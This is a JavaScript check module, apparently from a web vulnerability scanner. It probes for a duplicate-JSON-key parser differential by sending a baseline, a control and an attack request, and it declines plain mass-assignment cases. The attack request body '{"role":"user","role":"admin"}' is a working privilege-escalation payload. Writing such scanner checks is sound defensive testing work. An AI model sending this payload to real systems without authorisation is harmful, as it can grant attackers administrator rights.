'use strict';

/**
 * Duplicate JSON key differential.
 *
 * JSON parsers disagree about duplicate keys: a validator that reads the first
 * `role` sees `user`, while a backend whose parser keeps the last one applies
 * `admin`. The same bytes pass the check and change the privilege.
 *
 * The proof is three requests:
 *   1. baseline: `{"role":"user"}` must be accepted as user (the endpoint works);
 *   2. control: `{"role":"admin"}` alone must be rejected (the value is actually
 *      protected, so this is not plain mass assignment);
 *   3. attack: `{"role":"user","role":"admin"}` must come back as admin.
 *
 * Only when (2) is refused and (3) is accepted does the parser disagreement
 * matter. If admin alone is accepted, mass-assignment owns the finding and this
 * template declines.
 */
const util = require('../util');

function post(ctx, path, body) {
  return ctx.http(path, {
    method: 'POST',
    body: JSON.stringify(body),
    headers: { 'Content-Type': 'application/json' },
  });
}

module.exports = {
  id: 'json-duplicate-key',
  name: 'Duplicate JSON key differential',
  category: 'Injection',
  severity: 'High',
  description:
    'Sends a JSON object with a duplicated privileged key. It first proves the baseline value works and the privileged value alone is refused, then sends both keys in one object. A response that applies the privileged value proves the validator and the backend selected different occurrences of the same key (first vs last). It declines when the privileged value alone is accepted, which is ordinary mass assignment.',
  tags: ['json', 'parser-differential', 'mass-assignment', 'waf-bypass'],
  params: [
    { name: 'path', label: 'Endpoint path', default: '/api/dup-profile', placeholder: '/api/profile' },
    { name: 'key', label: 'Duplicated key', default: 'role' },
    { name: 'safeValue', label: 'Baseline value', default: 'user' },
    { name: 'privilegedValue', label: 'Privileged value', default: 'admin' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/api/dup-profile');
    const key = String(ctx.params.key || 'role');
    const safeValue = String(ctx.params.safeValue || 'user');
    const privilegedValue = String(ctx.params.privilegedValue || 'admin');
    const marker = `"${key}":"${privilegedValue}"`;
    const safeMarker = `"${key}":"${safeValue}"`;

    const baseline = await post(ctx, path, { [key]: safeValue });
    if (!baseline.ok) {
      ctx.log(`baseline request failed: ${baseline.error}`);
      return;
    }
    const baselineBody = String(baseline.body || '').replace(/\s+/g, '');
    if (!baselineBody.includes(safeMarker)) {
      ctx.log(`the baseline value is not reflected as ${safeMarker}; the endpoint contract is unknown`);
      return;
    }

    /* Control: the privileged value on its own must be refused. If it is
       accepted, this is mass assignment, not a duplicate-key differential. */
    const control = await post(ctx, path, { [key]: privilegedValue });
    const controlBody = String(control.body || '').replace(/\s+/g, '');
    if (control.ok && controlBody.includes(marker)) {
      ctx.log('the privileged value is accepted on its own; mass-assignment owns this finding');
      return;
    }

    /* Attack: the same key twice. A first-key validator reads safeValue; a
       last-key backend applies privilegedValue. */
    const raw = `{"${key}":"${safeValue}","${key}":"${privilegedValue}"}`;
    const res = await ctx.http(path, {
      method: 'POST',
      body: raw,
      headers: { 'Content-Type': 'application/json' },
    });
    if (!res.ok) {
      ctx.log(`duplicate-key request failed: ${res.error}`);
      return;
    }
    const body = String(res.body || '').replace(/\s+/g, '');
    if (!body.includes(marker)) {
      ctx.log('the duplicate key did not apply the privileged value');
      return;
    }

    ctx.finding({
      severity: 'High',
      title: `Duplicate JSON key applies "${privilegedValue}" for "${key}" after the validator read "${safeValue}"`,
      endpoint: res.url,
      param: key,
      payload: raw,
      confidence: 'confirmed',
      evidence: {
        status: res.status,
        baseline: `"${key}":"${safeValue}" was accepted as ${safeValue}`,
        control: control.ok
          ? `"${key}":"${privilegedValue}" alone returned status ${control.status} without applying it`
          : `"${key}":"${privilegedValue}" alone was refused with status ${control.status}`,
        duplicate: `the same key twice applied "${privilegedValue}"`,
        parsed: 'the validator and the backend selected different duplicate-key occurrences',
        sample: util.snippet(body, marker, 160),
      },
    });
  },
};